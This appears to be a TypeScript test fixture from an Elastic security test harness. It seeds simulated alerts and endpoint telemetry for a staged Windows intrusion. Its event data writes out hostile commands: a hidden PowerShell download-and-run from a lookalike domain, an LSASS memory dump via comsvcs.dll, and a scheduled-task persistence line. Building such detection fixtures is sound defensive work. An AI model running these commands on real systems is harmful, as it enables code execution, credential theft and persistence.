/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import type { SeededAlert } from '@kbn/alertzero-journey-harness';

export const PROCESS_EVENTS_STREAM = 'logs-endpoint.events.process-default';
export const NETWORK_EVENTS_STREAM = 'logs-endpoint.events.network-default';

export interface EndpointEvent {
  index: typeof PROCESS_EVENTS_STREAM | typeof NETWORK_EVENTS_STREAM;
  id: string;
  document: { '@timestamp': string; [field: string]: unknown };
}

const USER = { name: 'm.kowalski', id: 'S-1-5-21-2718281828-314159265-1618033988-1142' };
const AGENT_ID = '7f3c2b19-5a84-4d6e-9c01-b2e8a4d95f37';

const PS = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
const WINWORD = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE';
const OUTLOOK = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE';
const STAGER = 'C:\\Users\\m.kowalski\\AppData\\Local\\Temp\\OneDriveSync.exe';
const DUMP = 'C:\\Users\\m.kowalski\\AppData\\Local\\Temp\\wd.tmp';

/** The unknown endpoint the payload is fetched from and calls back to. */
const REMOTE = { ip: '45.155.205.87', domain: 'cdn-micros0ft-update.com' };

const prefixed = (prefix: string, fields: Record<string, unknown>) =>
  Object.fromEntries(Object.entries(fields).map(([key, value]) => [`${prefix}.${key}`, value]));

const signed = (prefix: string, subject: string) =>
  prefixed(`${prefix}.code_signature`, {
    exists: true,
    trusted: true,
    status: 'trusted',
    subject_name: subject,
  });

const unsigned = (prefix: string) =>
  prefixed(`${prefix}.code_signature`, { exists: false, trusted: false });

interface Step {
  minutesAgo: number;
  rule: string;
  severity: 'medium' | 'high' | 'critical';
  riskScore: number;
  reason: string;
  tactic: string;
  fields: Record<string, unknown>;
}

const processStart = (name: string, executable: string, pid: number, commandLine: string) => ({
  'event.category': ['process'],
  'event.action': 'start',
  'process.name': name,
  'process.executable': executable,
  'process.pid': pid,
  'process.command_line': commandLine,
});

/** One intrusion in four steps: document macro, payload download, LSASS dump, persistence. */
const steps = (entity: (name: string) => string): Step[] => {
  const parent = (name: string, executable: string, id: string) => ({
    'process.parent.name': name,
    'process.parent.executable': executable,
    'process.parent.entity_id': entity(id),
  });
  const stager = {
    ...parent('OneDriveSync.exe', STAGER, 'stager'),
    ...unsigned('process.parent'),
  };
  return [
    {
      minutesAgo: 24,
      rule: 'Microsoft Office Application Spawned PowerShell',
      severity: 'high',
      riskScore: 73,
      reason: 'WINWORD.EXE started a hidden PowerShell command that downloads a program',
      tactic: 'Execution',
      fields: {
        ...parent('WINWORD.EXE', WINWORD, 'winword'),
        ...signed('process.parent', 'Microsoft Corporation'),
        ...processStart(
          'powershell.exe',
          PS,
          6120,
          `powershell.exe -nop -w hidden -c "iwr https://${REMOTE.domain}/od/sync.bin -OutFile ${STAGER}; Start-Process ${STAGER}"`
        ),
        'process.entity_id': entity('powershell'),
      },
    },
    {
      minutesAgo: 22,
      rule: 'Unsigned Executable in Temp Directory Made Network Connection',
      severity: 'high',
      riskScore: 73,
      reason: `OneDriveSync.exe connected to ${REMOTE.domain}`,
      tactic: 'Command and Control',
      fields: {
        ...parent('powershell.exe', PS, 'powershell'),
        ...signed('process.parent', 'Microsoft Windows'),
        ...unsigned('process'),
        'event.category': ['network'],
        'event.action': 'connection_attempted',
        'process.name': 'OneDriveSync.exe',
        'process.pid': 7044,
        'process.executable': STAGER,
        'process.entity_id': entity('stager'),
        'process.command_line': STAGER,
        'source.ip': '10.20.14.37',
        'destination.ip': REMOTE.ip,
        'destination.domain': REMOTE.domain,
        'network.direction': 'egress',
      },
    },
    {
      minutesAgo: 17,
      rule: 'LSASS Memory Dump via comsvcs.dll',
      severity: 'critical',
      riskScore: 91,
      reason: 'rundll32.exe wrote a memory dump of lsass.exe',
      tactic: 'Credential Access',
      fields: {
        ...stager,
        ...processStart(
          'rundll32.exe',
          'C:\\Windows\\System32\\rundll32.exe',
          7388,
          `rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 704 ${DUMP} full`
        ),
        'process.entity_id': entity('rundll32'),
      },
    },
    {
      minutesAgo: 13,
      rule: 'Scheduled Task Created for Executable in User Temp Directory',
      severity: 'medium',
      riskScore: 47,
      reason: 'schtasks.exe registered OneDriveSync.exe to run at every logon',
      tactic: 'Persistence',
      fields: {
        ...stager,
        ...processStart(
          'schtasks.exe',
          'C:\\Windows\\System32\\schtasks.exe',
          7512,
          `schtasks.exe /create /tn "OneDrive Standalone Update" /tr ${STAGER} /sc onlogon /rl highest /f`
        ),
        'process.entity_id': entity('schtasks'),
      },
    },
  ];
};

/**
 * The J2a incident as a real model reads it: the alerts generation and FP/TP analysis load, and
 * the endpoint events the analysis grounds its verdict on. `runId` keeps the host, its events and
 * the process ids apart between runs.
 */
export const j2aSeed = (
  runId: string,
  now = new Date()
): { hostId: string; alerts: SeededAlert[]; events: EndpointEvent[] } => {
  const hostId = runId;
  const host = {
    'host.name': 'FIN-WS-0417',
    'host.id': hostId,
    'host.os.type': 'windows',
    'agent.id': AGENT_ID,
    'user.name': USER.name,
    'user.id': USER.id,
  };
  const entity = (name: string) => Buffer.from(`${runId}:${name}`).toString('base64');
  const at = (minutesAgo: number) => new Date(now.getTime() - minutesAgo * 60_000).toISOString();
  const incident = steps(entity);

  const alerts = incident.map(
    ({ minutesAgo, rule, severity, riskScore, reason, tactic, fields }): SeededAlert => ({
      ...host,
      ...fields,
      '@timestamp': at(minutesAgo),
      'kibana.alert.original_time': at(minutesAgo),
      'kibana.alert.start': at(minutesAgo),
      'kibana.alert.status': 'active',
      'kibana.alert.workflow_status': 'open',
      'kibana.alert.rule.name': rule,
      'kibana.alert.rule.rule_type_id': 'siem.queryRule',
      'kibana.alert.rule.consumer': 'siem',
      'kibana.alert.rule.producer': 'siem',
      'kibana.alert.severity': severity,
      'kibana.alert.risk_score': riskScore,
      'kibana.alert.reason': reason,
      'kibana.alert.rule.threat.tactic.name': tactic,
      'event.kind': 'signal',
    })
  );

  // How the document was opened: telemetry only, no rule fired on it.
  const opened = {
    minutesAgo: 26,
    fields: {
      ...processStart(
        'WINWORD.EXE',
        WINWORD,
        5884,
        `"${WINWORD}" "C:\\Users\\m.kowalski\\Downloads\\Invoice_Q4_overdue.docm"`
      ),
      'process.entity_id': entity('winword'),
      'process.parent.name': 'OUTLOOK.EXE',
      'process.parent.executable': OUTLOOK,
      ...signed('process.parent', 'Microsoft Corporation'),
    },
  };
  const events = [opened, ...incident].map(({ minutesAgo, fields }, index): EndpointEvent => {
    const network = 'destination.ip' in fields;
    return {
      index: network ? NETWORK_EVENTS_STREAM : PROCESS_EVENTS_STREAM,
      id: `${runId}-${index}`,
      document: {
        ...host,
        ...fields,
        '@timestamp': at(minutesAgo),
        'event.kind': 'event',
        ...(network ? { 'dns.question.name': REMOTE.domain } : {}),
      },
    };
  });

  return { hostId, alerts, events };
};
